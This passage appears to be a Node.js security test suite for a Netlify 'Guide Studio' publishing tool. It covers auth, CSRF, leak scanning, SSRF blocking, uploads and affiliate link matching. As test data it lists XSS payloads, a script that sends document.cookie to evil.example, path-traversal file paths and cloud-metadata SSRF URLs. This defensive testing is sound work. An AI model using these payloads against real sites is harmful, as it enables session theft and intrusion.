#!/usr/bin/env node
'use strict';
// Security tests for the Guide Studio. Runs every studio function and the AI edge function in-process
// with a throwaway password and the local draft store (.studio-data/), with no GitHub token, so nothing
// is ever committed and no paid API is called (Claude is stubbed).
//
//   npm run test:security     (run `npm run build` first: the leak scan reads the built site)
//
// Covers: the secret leak scan, sign-in on every endpoint (401), CSRF (missing x-studio or a forged or
// missing Origin, 403), HTML/script injection (lint FAIL, unsafe URLs neutralised, publish refused),
// the publish path allowlist (covers, ads, and in-article photos for the draft's own slug only), PNG-only
// uploads with a size cap, re-encoding that strips trailing bytes, in-article photos and comparison cards
// (alt text, explicit review, placement, the packaging disclosure), generic upstream errors, and the AI quota.
const path = require('path');
const { pathToFileURL } = require('url');

const ROOT = path.resolve(__dirname, '..');
const BASE = 'http://localhost:8888';
const FORGED = 'https://evil.example';
const PASSWORD = 'test-only-' + require('crypto').randomBytes(8).toString('hex');

const realProcessEnv = { ...process.env };
// A clean environment: a test password, no real keys, nothing that can reach GitHub.
for (const k of ['GITHUB_TOKEN', 'ANTHROPIC_API_KEY', 'KIE_API_KEY', 'STUDIO_SECRET', 'AWS_LAMBDA_FUNCTION_NAME', 'LAMBDA_TASK_ROOT']) delete process.env[k];
process.env.STUDIO_PASSWORD = PASSWORD;
// The renderer calls loadEnv(), which never overrides a variable that is already set: a test secret here
// keeps the real .env STUDIO_SECRET from changing the cookie key halfway through the run.
process.env.STUDIO_SECRET = 'test-only-' + require('crypto').randomBytes(16).toString('hex');
globalThis.Netlify = { env: { get: k => process.env[k] } };

let passed = 0, failed = 0;
function ok(cond, name, detail) {
  if (cond) { passed++; console.log(`  ok    ${name}`); }
  else { failed++; console.log(`  FAIL  ${name}${detail ? ` (${detail})` : ''}`); }
}
const load = rel => import(pathToFileURL(path.join(ROOT, rel)).href).then(m => m.default);
function request(pathname, { method = 'POST', body, cookie, xstudio = true, origin = BASE } = {}) {
  const headers = {};
  if (cookie) headers.cookie = cookie;
  if (xstudio) headers['x-studio'] = '1';
  if (origin) headers.origin = origin;
  if (body !== undefined) headers['content-type'] = 'application/json';
  return new Request(BASE + pathname, { method, headers, body: body === undefined ? undefined : JSON.stringify(body) });
}
const readJson = r => r.json().catch(() => ({}));

async function main() {
  // ---------- 1. leak scan ----------
  console.log('Secret leak scan');
  const { leakScan } = require('./lib/studio-build');
  // The real secret values: the process environment plus .env, read directly (never into process.env).
  const envFile = path.join(ROOT, '.env');
  const scanEnv = { ...realProcessEnv, ...(require('fs').existsSync(envFile) ? require('util').parseEnv(require('fs').readFileSync(envFile, 'utf8')) : {}) };
  ok(leakScan(undefined, scanEnv).length === 0, 'built site/ and edge-function lib hold no secret values or key patterns');
  const fs = require('fs'), os = require('os');
  const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'leak-'));
  fs.writeFileSync(path.join(tmp, 'a.html'), '<p>sk-ant-api03-AAAAAAAAAAAAAAAAAAAA</p>');
  fs.writeFileSync(path.join(tmp, 'b.js'), 'const t = "my-fake-secret-value-123";');
  const hits = leakScan([tmp], { KIE_API_KEY: 'my-fake-secret-value-123' });
  ok(hits.some(h => /Anthropic/.test(h)) && hits.some(h => /KIE_API_KEY/.test(h)), 'the scan catches a key pattern and a secret env value');
  ok(!hits.join(' ').includes('my-fake-secret-value-123'), 'scan findings never print the secret itself');
  fs.rmSync(tmp, { recursive: true, force: true });

  // ---------- 2. sign-in ----------
  console.log('Sign-in');
  const login = await load('netlify/functions/studio-login.mjs');
  let r = await login(request('/.netlify/functions/studio-login', { body: { password: 'wrong' } }));
  const wrong = await readJson(r);
  ok(r.status === 401 && wrong.error === 'sign_in_failed', 'wrong password → 401 sign_in_failed');
  r = await login(request('/.netlify/functions/studio-login', { body: 'not-an-object' }));
  ok(r.status === 401 && (await readJson(r)).error === 'sign_in_failed', 'bad body → the same 401 sign_in_failed');
  r = await login(request('/.netlify/functions/studio-login', { body: { password: PASSWORD }, xstudio: false }));
  ok(r.status === 403, 'sign-in without x-studio → 403');
  r = await login(request('/.netlify/functions/studio-login', { body: { password: PASSWORD }, origin: FORGED }));
  ok(r.status === 403, 'sign-in from a forged Origin → 403');
  // A deploy preview: Netlify gives functions no DEPLOY_PRIME_URL at runtime, so the page's own host must pass.
  const PREVIEW = 'https://deploy-preview-1--example.netlify.app';
  const previewReq = (origin) => new Request(PREVIEW + '/.netlify/functions/studio-login', { method: 'POST', headers: { 'x-studio': '1', origin, 'content-type': 'application/json' }, body: JSON.stringify({ password: 'wrong' }) });
  r = await login(previewReq(PREVIEW));
  ok(r.status === 401, 'sign-in from the deploy preview\'s own Origin → reaches the password check (401)', r.status);
  r = await login(previewReq('https://deploy-preview-2--example.netlify.app'));
  ok(r.status === 403, 'sign-in from another preview\'s Origin → 403', r.status);
  r = await login(previewReq('https://deploy-preview-1--example.netlify.app.evil.example'));
  ok(r.status === 403, 'sign-in from a look-alike Origin → 403', r.status);
  r = await login(request('/.netlify/functions/studio-login', { body: { password: PASSWORD } }));
  const setCookie = r.headers.get('set-cookie') || '';
  ok(r.status === 200 && /HttpOnly/.test(setCookie) && /SameSite=Strict/.test(setCookie) && /Max-Age=604800/.test(setCookie), 'right password → HttpOnly SameSite=Strict 7-day cookie');
  const httpsCookie = (await login(new Request('https://guides.example/.netlify/functions/studio-login', { method: 'POST', headers: { 'x-studio': '1', 'content-type': 'application/json' }, body: JSON.stringify({ password: PASSWORD }) }))).headers.get('set-cookie') || '';
  ok(/; Secure/.test(httpsCookie), 'the cookie is Secure on https');
  const cookie = setCookie.split(';')[0];
  r = await login(request('/.netlify/functions/studio-login', { method: 'DELETE' }));
  ok(/Max-Age=0/.test(r.headers.get('set-cookie') || ''), 'sign-out clears the cookie');
  const forgedCookie = 'lux_studio=v1.9999999999.' + 'a'.repeat(64);

  // ---------- 3. every endpoint: 401 / 403 ----------
  console.log('Auth and CSRF on every studio endpoint');
  const fns = ['studio-drafts', 'studio-preview', 'studio-image', 'studio-links', 'studio-publish', 'studio-quota'];
  const handlers = {};
  for (const name of fns) handlers[name] = await load(`netlify/functions/${name}.mjs`);
  for (const name of fns) {
    const h = handlers[name], p = `/.netlify/functions/${name}`;
    r = await h(request(p, { body: { action: 'x' } }));
    ok(r.status === 401, `${name}: no cookie → 401`, r.status);
    r = await h(request(p, { body: { action: 'x' }, cookie: forgedCookie }));
    ok(r.status === 401, `${name}: forged cookie → 401`, r.status);
    r = await h(request(p, { body: { action: 'x' }, cookie, xstudio: false }));
    ok(r.status === 403, `${name}: missing x-studio → 403`, r.status);
    r = await h(request(p, { body: { action: 'x' }, cookie, origin: FORGED }));
    ok(r.status === 403, `${name}: forged Origin → 403`, r.status);
  }
  const ai = await load('netlify/edge-functions/studio-ai.js');
  const aiReq = o => request('/studio/api/ai', { body: { task: 'revise', md: 'x', instruction: 'y' }, ...o });
  r = await ai(aiReq({}));
  ok(r.status === 401, 'AI edge function: no cookie → 401', r.status);
  r = await ai(aiReq({ cookie: forgedCookie }));
  ok(r.status === 401, 'AI edge function: forged cookie → 401', r.status);
  r = await ai(aiReq({ cookie, xstudio: false }));
  ok(r.status === 403, 'AI edge function: missing x-studio → 403', r.status);
  r = await ai(aiReq({ cookie, origin: FORGED }));
  ok(r.status === 403, 'AI edge function: forged Origin → 403', r.status);
  r = await ai(aiReq({ cookie, origin: null }));
  ok(r.status === 403, 'AI edge function: no Origin → 403', r.status);
  // The new image actions and the photo-plan AI task sit behind the same checks.
  for (const action of ['plan', 'photo', 'card', 'upload', 'choose']) {
    const p = '/.netlify/functions/studio-image', body = { action, id: '0123456789abcdef' };
    const res = [await handlers['studio-image'](request(p, { body })), await handlers['studio-image'](request(p, { body, cookie, xstudio: false })), await handlers['studio-image'](request(p, { body, cookie, origin: FORGED }))];
    ok(res[0].status === 401 && res[1].status === 403 && res[2].status === 403, `studio-image '${action}': no cookie 401, no x-studio 403, forged Origin 403`, res.map(x => x.status).join(','));
  }
  const photosReq = o => request('/studio/api/ai', { body: { task: 'photos', md: 'x' }, ...o });
  const pr = [await ai(photosReq({})), await ai(photosReq({ cookie, xstudio: false })), await ai(photosReq({ cookie, origin: FORGED }))];
  ok(pr[0].status === 401 && pr[1].status === 403 && pr[2].status === 403, "AI 'photos' task: no cookie 401, no x-studio 403, forged Origin 403", pr.map(x => x.status).join(','));

  // ---------- 4. injection ----------
  console.log('Injection');
  const drafts = handlers['studio-drafts'], preview = handlers['studio-preview'], publish = handlers['studio-publish'], image = handlers['studio-image'];
  const call = async (h, name, body) => { const res = await h(request(`/.netlify/functions/${name}`, { body, cookie })); return { status: res.status, body: await readJson(res) }; };
  const slug = require('fs').readdirSync(path.join(ROOT, 'content')).filter(f => f.endsWith('.md'))[0].replace(/\.md$/, '');
  const opened = await call(drafts, 'studio-drafts', { action: 'open-live', slug });
  ok(opened.status === 200, `open the live guide ${slug} as a draft`, opened.status);
  const d = opened.body.draft;
  try {
    const clean = await call(publish, 'studio-publish', { action: 'prepare', id: d.id });
    ok(clean.status === 200, 'publish prepare accepts the unchanged live guide', `${clean.status} ${clean.body.error || ''}`);

    const attacks = [
      ['<script>alert(1)</script>', /unsafe HTML tag/],
      ['<iframe src="https://evil.example"></iframe>', /unsafe HTML tag/],
      ['<img src="x.png" onerror="alert(1)">', /event attribute/],
      ['<style>body{display:none}</style>', /unsafe HTML tag/],
      ['<a href="javascript:alert(1)">x</a>', /unsafe URL scheme/],
      ['Read [this](javascript:alert(1)) now.', /unsafe link/],
      ['Read [this](data:text/html;base64,PHNjcmlwdD4=) now.', /unsafe link/],
      ['Read [this](http://example.com/plain) now.', /must be https/],
      // bypasses found by the security review: all must FAIL and none may render as HTML
      ['<img alt=">" src="x" onerror="alert(1)">', /raw HTML|event attribute/],
      ['<img/src="x"/onerror=alert(1)>', /raw HTML/],
      ['<a href="&#106;avascript:alert(1)">x</a>', /raw HTML/],
      ['<plaintext>', /raw HTML/],
      ['<!-- a --><img src=x onerror=alert(1)><!-- b -->', /raw HTML/]
    ];
    const lines = d.md.split('\n');
    const at = lines.findIndex(l => /^:::warn/.test(l));
    for (const [attack, expect] of attacks) {
      const md = [...lines.slice(0, at), attack, '', ...lines.slice(at)].join('\n');
      const p = await call(preview, 'studio-preview', { id: d.id, md });
      ok(p.status === 200 && p.body.checks.some(c => c.level === 'FAIL' && expect.test(c.m)), `lint FAILs: ${attack.slice(0, 50)}`, `${p.status} ${p.body.error || ''}`);
      if (/^</.test(attack)) ok(!String(p.body.html).includes(attack), `renderer shows it as text, never HTML: ${attack.slice(0, 40)}`);
      if (/^Read \[this\]\((javascript|data):/.test(attack)) ok(!/href="(javascript|data):/i.test(p.body.html) && p.body.html.includes('href="#"'), `renderer neutralises the ${attack.match(/\((\w+):/)[1]}: link`);
    }
    // frontmatter values that reach attributes on the directory page
    const colorMd = d.md.replace(/^color:.*$/m, 'color: "#1a4a1a\\"><img src=x onerror=alert(1)>"');
    const pc = await call(preview, 'studio-preview', { id: d.id, md: colorMd });
    ok(pc.body.checks.some(c => c.level === 'FAIL' && /color must be a hex/.test(c.m)), 'lint FAILs a color value that is not a hex colour');
    const datedMd = d.md.replace(/^added:.*$/m, 'added: 2026-01-01"><b>');
    const pd = await call(preview, 'studio-preview', { id: d.id, md: datedMd });
    ok(pd.body.checks.some(c => c.level === 'FAIL' && /added must be a date/.test(c.m)), 'lint FAILs an added value that is not a date');
    const bad = [...lines.slice(0, at), '<script>fetch("https://evil.example/?c="+document.cookie)</script>', '', ...lines.slice(at)].join('\n');
    await call(drafts, 'studio-drafts', { action: 'save', id: d.id, md: bad });
    const refused = await call(publish, 'studio-publish', { action: 'prepare', id: d.id });
    ok(refused.status === 422, 'publish refuses a draft with a <script> injection (server re-runs the checks)', refused.status);
    const refusedCommit = await call(publish, 'studio-publish', { action: 'commit', id: d.id, linksChecked: true });
    ok(refusedCommit.status === 422, 'commit also refuses it, whatever the client claims', refusedCommit.status);
    await call(drafts, 'studio-drafts', { action: 'save', id: d.id, md: d.md });

    // ---------- 5. publish path allowlist ----------
    console.log('Publish path allowlist');
    const studio = require('../netlify/functions/lib/studio.js');
    for (const evil of ['../netlify/functions/studio-login.mjs', 'assets/covers/../../_headers', `assets/covers/other-guide-1.png`, 'index.html']) {
      const dd = await studio.getDraft(d.id);
      dd.images = { [evil]: { key: 'img/none', mime: 'image/png', kind: 'cover' } };
      await studio.saveDraft(dd);
      const res = await call(publish, 'studio-publish', { action: 'prepare', id: d.id });
      ok(res.status === 400, `refuses the image path ${evil}`, res.status);
      const blob = await call(publish, 'studio-publish', { action: 'blob', id: d.id, path: evil });
      ok(blob.status === 400 || blob.status === 404, `blob upload refuses ${evil}`, blob.status);
    }
    // In-article photos: assets/guides/<slug>-<name>-<n>.jpg for this draft's own slug, nothing else.
    for (const evil of [`assets/guides/other-guide-hero-1.jpg`, `assets/guides/${slug}-../../x-1.jpg`, `assets/guides/${slug}-hero-1.jpg.html`, `assets/guides/${slug}-Hero-1.jpg`,
      `assets/guides/${slug}-hero-1.png`, `assets/guides/${slug}-hero.jpg`, `assets/guides/${slug}--1.jpg`, `assets/guides/x/${slug}-hero-1.jpg`, `assets/guides/${slug}-hero-1.jpg/../../../_headers`]) {
      const dd = await studio.getDraft(d.id);
      dd.images = { [evil]: { key: 'img/none', mime: 'image/jpeg', kind: 'cover' } };
      await studio.saveDraft(dd);
      const res = await call(publish, 'studio-publish', { action: 'prepare', id: d.id });
      ok(res.status === 400, `refuses the photo path ${evil}`, res.status);
      const blob = await call(publish, 'studio-publish', { action: 'blob', id: d.id, path: evil });
      ok(blob.status === 400 || blob.status === 404, `blob upload refuses ${evil}`, blob.status);
    }
    { // a draft whose slug is a prefix of another guide's slug cannot write that guide's photos
      const longer = require('fs').readdirSync(path.join(ROOT, 'content')).map(f => f.replace(/\.md$/, '')).find(x => x.split('-').length >= 3);
      const prefix = longer.split('-').slice(0, 2).join('-');
      const dd = await studio.getDraft(d.id);
      const target = `assets/guides/${longer}-hero-1.jpg`;
      dd.md = dd.md.replace(/^slug:.*$/m, `slug: ${prefix}`);
      dd.images = { [target]: { key: 'img/none', mime: 'image/jpeg', kind: 'photo' } };
      await studio.saveDraft(dd);
      const blob = await call(publish, 'studio-publish', { action: 'blob', id: d.id, path: target });
      ok(blob.status === 400, `draft "${prefix}" cannot upload ${target} (it belongs to /guide-${longer})`, blob.status);
      dd.md = d.md; await studio.saveDraft(dd);
    }
    { // the draft's own photo path passes, and a photo whose line was deleted is dropped at prepare
      const dd = await studio.getDraft(d.id);
      const mine = `assets/guides/${slug}-studio-test-1.jpg`, gone = `assets/guides/${slug}-deleted-1.jpg`;
      const smallJpg = require('./lib/jpeg').encode({ width: 8, height: 8, channels: 3, data: new Uint8Array(192).fill(180) }, 80);
      await studio.store.setBin(`img/${d.id}/pick-test-a`, smallJpg); await studio.store.setBin(`img/${d.id}/pick-test-b`, smallJpg);
      const mdLines = d.md.split('\n'); const w = mdLines.findIndex(l => /^:::warn/.test(l));
      dd.md = [...mdLines.slice(0, w), `![A test photo](${mine})`, '', ...mdLines.slice(w)].join('\n');
      dd.images = { [mine]: { key: `img/${d.id}/pick-test-a`, mime: 'image/jpeg', kind: 'photo' }, [gone]: { key: `img/${d.id}/pick-test-b`, mime: 'image/jpeg', kind: 'photo' } };
      await studio.saveDraft(dd);
      const res = await call(publish, 'studio-publish', { action: 'prepare', id: d.id });
      ok(res.status === 200 && res.body.images.includes(mine), `accepts the draft's own photo path ${mine}`, `${res.status} ${res.body.error || ''}`);
      ok(res.status === 200 && !res.body.images.includes(gone), 'drops a picked photo whose line is no longer in the guide');
      dd.md = d.md;
    }
    { const dd = await studio.getDraft(d.id); dd.md = d.md; dd.images = {}; await studio.saveDraft(dd); }
    const prep2 = await call(publish, 'studio-publish', { action: 'prepare', id: d.id });
    const noCheck = await call(publish, 'studio-publish', { action: 'commit', id: d.id, linksChecked: true });
    ok(prep2.status === 200 && noCheck.status === 400 && /Check the links/.test(noCheck.body.error || ''), 'commit refuses until the server itself has checked every link (the client cannot claim it)', noCheck.status);

    // ---------- link checks cannot probe private networks ----------
    console.log('Link checks (SSRF)');
    const links = handlers['studio-links'];
    const lc = await call(links, 'studio-links', { action: 'check', urls: ['http://example.com/', 'https://127.0.0.1/', 'https://169.254.169.254/latest/meta-data/', 'https://localhost:9001/', 'https://[::1]/'] });
    ok(lc.status === 200 && lc.body.results.every(r => r.ok === false && r.status === 'not a public https address'), 'http, loopback, link-local and localhost URLs are refused without a request', JSON.stringify(lc.body.results && lc.body.results.map(r => r.status)));

    // Sites that turn away data-centre requests (403) do not block publish; dead links (404) still do.
    console.log('Link checks (bot-blocking sites)');
    const realFetch = globalThis.fetch;
    const codes = { '/forbidden': 403, '/limited': 429, '/gone': 404, '/fine': 200 };
    globalThis.fetch = async (u) => new Response(null, { status: codes[new URL(u).pathname] || 500 });
    try {
      const host = 'https://93.184.215.14';
      const bc = await call(links, 'studio-links', { action: 'check', urls: Object.keys(codes).map(p => host + p) });
      const by = Object.fromEntries((bc.body.results || []).map(r => [new URL(r.url).pathname, r]));
      ok(by['/forbidden'] && by['/forbidden'].ok === true && by['/forbidden'].unverified === true && by['/limited'].ok === true && by['/limited'].unverified === true, '403 and 429 come back ok but unverified', JSON.stringify(bc.body.results));
      ok(by['/gone'] && by['/gone'].ok === false && by['/gone'].status === 404, 'a 404 still fails the check');
      ok(by['/fine'] && by['/fine'].ok === true && !by['/fine'].unverified, 'a 200 is ok and verified');
      // fda.gov answers 404 to servers for live pages: unverified, while a 404 elsewhere still fails.
      const fc = await call(links, 'studio-links', { action: 'check', urls: ['https://www.fda.gov/gone', 'https://fda.gov.evil.example/gone'] });
      const [fda, fake] = fc.body.results || [];
      ok(fda && fda.ok === true && fda.unverified === true && fake && fake.ok === false, 'a 404 from fda.gov is unverified; a look-alike host still fails', JSON.stringify(fc.body.results));
    } finally { globalThis.fetch = realFetch; }

    // ---------- 6. uploads ----------
    console.log('Uploads');
    const jpeg = Buffer.from([0xff, 0xd8, 0xff, 0xe0, 0, 0x10, 0x4a, 0x46, 0x49, 0x46, 0, 1]).toString('base64');
    let u = await call(image, 'studio-image', { action: 'upload', id: d.id, kind: 'promo', data: jpeg });
    ok(u.status === 400, 'a JPEG upload is refused (PNG only)', u.status);
    u = await call(image, 'studio-image', { action: 'upload', id: d.id, kind: 'promo', data: Buffer.from('<svg onload="alert(1)"></svg>').toString('base64') });
    ok(u.status === 400, 'an SVG/HTML upload is refused', u.status);
    const png = require('./lib/png');
    const img = { width: 40, height: 40, channels: 4, data: Buffer.alloc(40 * 40 * 4, 200) };
    const pngBytes = Buffer.concat([png.encode(img), Buffer.from('<script>alert(1)</script>')]);   // trailing junk after IEND
    u = await call(image, 'studio-image', { action: 'upload', id: d.id, kind: 'promo', data: pngBytes.toString('base64') });
    ok(u.status === 200, 'a PNG upload is accepted', u.status);
    const cid = u.body.draft && u.body.draft.candidates.slice(-1)[0].cid;
    const ch = await call(image, 'studio-image', { action: 'choose', id: d.id, cid });
    ok(ch.status === 200, 'choosing the upload re-encodes it', ch.status);
    if (ch.status === 200) {
      const dd = await studio.getDraft(d.id);
      const pick = Object.values(dd.images)[0];
      const stored = await studio.store.getBin(pick.key);
      ok(stored[0] === 0xff && stored[1] === 0xd8 && !stored.includes(Buffer.from('<script>')), 'the stored ad is a fresh JPEG with none of the uploaded bytes after the image');
    }

    // ---------- in-article photos and comparison cards ----------
    console.log('In-article photos and comparison cards');
    const jpegWidth = b => { for (let i = 2; i < b.length - 9; i++) if (b[i] === 0xff && (b[i + 1] === 0xc0 || b[i + 1] === 0xc2)) return b.readUInt16BE(i + 7); return 0; };
    const junk = Buffer.from('<script>alert(1)</script>');
    const photoPng = (w, h, v) => Buffer.concat([png.encode({ width: w, height: h, channels: 3, data: Buffer.alloc(w * h * 3, v) }), junk]).toString('base64');
    u = await call(image, 'studio-image', { action: 'upload', id: d.id, kind: 'photo', alt: 'A test photo', data: jpeg });
    ok(u.status === 400, 'a JPEG sent straight to the server as a photo is refused (the browser converts it first)', u.status);
    { const big = png.encode({ width: 1, height: 1, channels: 3, data: Buffer.alloc(3) }); big.writeUInt32BE(30000, 16); big.writeUInt32BE(30000, 20);
      u = await call(image, 'studio-image', { action: 'upload', id: d.id, kind: 'photo', alt: 'x', data: big.toString('base64') });
      ok(u.status === 400, 'a PNG that claims a 30000×30000 canvas is refused before decoding', u.status); }
    u = await call(image, 'studio-image', { action: 'upload', id: d.id, kind: 'photo', alt: 'A [test](javascript:x) photo', name: '../../Etc Passwd', data: photoPng(300, 200, 120) });
    ok(u.status === 200, 'a PNG photo upload is accepted', u.status);
    const up = u.body.draft.candidates.slice(-1)[0];
    ok(up.name === 'etc-passwd' && !/[[\]()]/.test(up.alt), 'the file-name word and alt text are cleaned', `${up.name} | ${up.alt}`);
    let cu = await call(image, 'studio-image', { action: 'choose', id: d.id, cid: up.cid });
    ok(cu.status === 400 && /cursor/.test(cu.body.error || ''), 'choosing a photo with no place to put it is refused', cu.status);
    const warnLine = d.md.split('\n').findIndex(l => /^:::warn/.test(l)) + 1;
    const promoLine = d.md.split('\n').findIndex(l => /^:::promo/.test(l)) + 2;
    cu = await call(image, 'studio-image', { action: 'choose', id: d.id, cid: up.cid, line: promoLine });
    ok(cu.status === 400 && /ad boxes/.test(cu.body.error || ''), 'a photo never goes inside the ad box (cursor in :::promo is refused)', `${cu.status} ${cu.body.error || ''}`);
    cu = await call(image, 'studio-image', { action: 'choose', id: d.id, cid: up.cid, line: warnLine });
    ok(cu.status === 200, 'choosing it with the cursor line places it', `${cu.status} ${cu.body.error || ''}`);
    if (cu.status === 200) {
      const dd = await studio.getDraft(d.id);
      const p = Object.keys(dd.images).find(k => dd.images[k].kind === 'photo');
      ok(new RegExp(`^assets/guides/${slug}-etc-passwd-\\d+\\.jpg$`).test(p || ''), 'the photo path is assets/guides/<slug>-<name>-<n>.jpg', p);
      const stored = await studio.store.getBin(dd.images[p].key);
      ok(stored[0] === 0xff && stored[1] === 0xd8 && !stored.includes(junk) && jpegWidth(stored) === 1200, 'the stored photo is a fresh 1200 px JPEG with none of the uploaded trailing bytes', jpegWidth(stored));
      const lines2 = dd.md.split('\n'), at2 = lines2.findIndex(l => l.includes(`](${p})`));
      ok(at2 > 1 && lines2[at2 - 1] === '' && lines2[at2 - 2].trim() === ':::' && lines2[at2 + 1] === '', 'the line goes after the end of the block the cursor was in (the :::warn closer), on its own line', lines2.slice(at2 - 2, at2 + 2).join(' / '));
    }

    // An AI photo goes in at its slot's place (brand names and logos are allowed, so there is no review tick).
    let pl = await call(image, 'studio-image', { action: 'plan', id: d.id, plan: { style: 'x', images: [{ name: '../Hero Shot', aspect: '7:1', after: d.md.split('\n').find(l => /^## /.test(l)).replace(/^##\s+/, ''), alt: 'A hero photo', prompt: 'an unbranded kettle' }, { name: 'hero-shot', prompt: 'y' }] } });
    const slots = pl.body.draft.photoPlan.slots;
    ok(pl.status === 200 && slots[0].name === 'hero-shot' && slots[0].aspect === '3:2' && slots[1].name === 'hero-shot-2', 'the photo plan is cleaned: file-name words, unique names, known aspects', JSON.stringify(slots.map(x => [x.name, x.aspect])));
    { const dd = await studio.getDraft(d.id); const cid = 'feedfacefeedface';
      await studio.store.setBin(`img/${d.id}/cand-${cid}`, Buffer.from(photoPng(600, 400, 90), 'base64'));
      dd.candidates.push({ cid, kind: 'photo', sid: slots[0].sid, source: 'kie', state: 'ready', key: `img/${d.id}/cand-${cid}`, mime: 'image/png' });
      await studio.saveDraft(dd);
      cu = await call(image, 'studio-image', { action: 'choose', id: d.id, cid });
      ok(cu.status === 200 && cu.body.draft.md.includes(`![A hero photo](assets/guides/${slug}-hero-shot-1.jpg)`), 'an AI photo goes in after the slot\'s heading, with the slot\'s alt text', `${cu.status} ${cu.body.error || ''}`); }

    // Comparison cards: composed on the server from two PNGs, reviewed, and they add the packaging disclosure.
    let cd = await call(image, 'studio-image', { action: 'card', id: d.id, usual: { data: jpeg, name: 'A' }, swap: { data: photoPng(100, 100, 50), name: 'B' } });
    ok(cd.status === 400, 'a card refuses a photo that is not a PNG', cd.status);
    cd = await call(image, 'studio-image', { action: 'card', id: d.id, usual: { data: photoPng(300, 400, 60), name: 'Usual Brand Ketchup' }, swap: { data: photoPng(300, 400, 30), name: 'Cleaner Brand Ketchup' }, caption: 'Same aisle' });
    ok(cd.status === 200, 'a card is composed from two PNG product photos', `${cd.status} ${cd.body.error || ''}`);
    const card = cd.body.draft && cd.body.draft.candidates.slice(-1)[0];
    if (card) {
      cu = await call(image, 'studio-image', { action: 'choose', id: d.id, cid: card.cid, line: warnLine });
      ok(cu.status === 400, 'a card cannot be used until a person ticks the product check', cu.status);
      cu = await call(image, 'studio-image', { action: 'choose', id: d.id, cid: card.cid, line: warnLine, reviewed: true });
      ok(cu.status === 200, 'after the tick the card goes in', `${cu.status} ${cu.body.error || ''}`);
      if (cu.status === 200) {
        const dd = await studio.getDraft(d.id), fm = require('./lib/frontmatter').parseFrontmatter(dd.md).data;
        ok(/brand's own packaging/.test(fm.disclosure || ''), 'the disclosure gains the line about brands\' own packaging', fm.disclosure);
        const p = Object.keys(dd.images).find(k => dd.images[k].kind === 'card');
        const stored = await studio.store.getBin(dd.images[p].key);
        ok(stored[0] === 0xff && stored[1] === 0xd8 && !stored.includes(junk) && jpegWidth(stored) === 1200, 'the card is a fresh 1200 px JPEG');
        const pv = await call(preview, 'studio-preview', { id: d.id, md: dd.md });
        ok(pv.status === 200 && !pv.body.checks.some(c => c.level === 'FAIL' && /assets\/guides/.test(c.m)), 'the preview finds the picked photos (no missing-file FAIL)', JSON.stringify((pv.body.checks || []).filter(c => c.level === 'FAIL').map(c => c.m)));
      }
    }

    // Two requests at once never overwrite each other's change (a Kie poll used to wipe a card composed meanwhile).
    { const before = (await studio.getDraft(d.id)).candidates.length;
      const [a, b2] = await Promise.all([
        call(image, 'studio-image', { action: 'upload', id: d.id, kind: 'photo', alt: 'Parallel one', data: photoPng(120, 80, 10) }),
        call(image, 'studio-image', { action: 'card', id: d.id, usual: { data: photoPng(100, 100, 70), name: 'One' }, swap: { data: photoPng(100, 100, 20), name: 'Two' } })]);
      const after = (await studio.getDraft(d.id)).candidates;
      ok(a.status === 200 && b2.status === 200 && after.length === before + 2 && after.some(x => x.alt === 'Parallel one') && after.some(x => x.kind === 'card' && x.usual === 'One'),
        'an upload and a card at the same moment both land in the draft (atomic updates)', `${before} → ${after.length}`); }

    // Placement rules, directly.
    const photos = require('./lib/photos');
    const doc = ['---', 'slug: t', '---', '## One', '', 'Why it matters.', 'Second line.', '', ':::promo', 'Ad copy.', ':::', '', 'Last.'].join('\n');
    ok(photos.placeImageLine(doc, 'IMG', { after: 'One' }).split('\n').indexOf('IMG') === 8, 'after a heading, the photo follows the section\'s opening paragraph');
    let threw = ''; try { photos.placeImageLine(doc, 'IMG', { line: 10 }); } catch (e) { threw = e.message; }
    ok(/ad boxes/.test(threw), 'the cursor inside :::promo is refused', threw);
    threw = ''; try { photos.placeImageLine(doc, 'IMG', { after: 'nowhere at all' }); } catch (e) { threw = e.message; }
    ok(/is not in the guide/.test(threw), 'a "goes after" text that is not in the guide is refused with a clear message', threw);

    // "Use in guide": finding the product's link to swap for the affiliate link.
    const lm = require('../site/studio/linkmatch.js');
    const AFF = 'https://aff.example/chosen?tag=lu';
    const oil = { brand: 'Chosen Foods', name: '100% Pure Avocado Oil', productUrl: 'https://chosenfoods.com/products/avocado-oil' };
    const g = (body, sources) => ['## Oils', '', body, '', '## Sources', '', `1. [Chosen Foods testing](${sources || 'https://chosenfoods.com/products/avocado-oil/'})`].join('\n');
    let m = lm.matchProductLink(g('Buy [Chosen Foods avocado oil](https://www.chosenfoods.com/products/avocado-oil/?utm=x) today.'), oil, AFF);
    ok(m.how === 'page' && m.matches.length === 1, 'www., a trailing slash and a ?query still count as the same product page', m.how);
    let out = lm.applyLinks(g('Buy [Chosen Foods avocado oil](https://www.chosenfoods.com/products/avocado-oil/?utm=x) today.'), m.matches, AFF);
    ok(out.includes(`[Chosen Foods avocado oil](${AFF})`) && out.includes('1. [Chosen Foods testing](https://chosenfoods.com/products/avocado-oil/)'),
      'the body link is swapped and the Sources citation of the same page is left alone');
    m = lm.matchProductLink(g('It passed the 2020 UC Davis study. See [chosenfoods.com](https://chosenfoods.com/pages/our-oils).'), oil, AFF);
    ok(m.how === 'site' && m.matches[0].url === 'https://chosenfoods.com/pages/our-oils', 'another page on the brand\'s own site is offered (the user confirms it)', m.how);
    m = lm.matchProductLink(g('Try [Chosen Foods](https://chosenfoods.com/a) or the [Chosen Foods spray](https://chosenfoods.com/b).'), { brand: 'Chosen Foods', name: 'Avocado Oil Spray', productUrl: 'https://chosenfoods.com/products/spray' }, AFF);
    ok(m.how === 'site' && m.matches[0].url === 'https://chosenfoods.com/b', 'with two links on the brand site, the one naming the product wins', m.how);
    m = lm.matchProductLink(g('Read [our story](https://chosenfoods.com/a) and [their farms](https://chosenfoods.com/b).'), oil, AFF);
    ok(m.how === '' && m.tied.length === 2, 'two equally likely links are not guessed: the user is told which ones', m.how);
    const shop = { brand: 'Chosen Foods', name: 'Avocado Oil', productUrl: 'https://www.amazon.com/dp/B00ABC' };
    m = lm.matchProductLink(g('Compare [this pan](https://www.amazon.com/dp/B0PAN) for cooking.'), shop, AFF);
    ok(m.how === '', 'on a shop site, a link that does not name the product is never swapped', m.how);
    m = lm.matchProductLink(g('Compare [Chosen Foods avocado oil](https://www.target.com/p/123).'), shop, AFF);
    ok(m.how === 'name', 'a link whose text names the brand is offered when the page is elsewhere', m.how);
    m = lm.matchProductLink(g(`Already [Chosen Foods](${AFF}).`), oil, AFF);
    ok(m.how === 'already', 'a guide that already uses the affiliate link is left alone', m.how);
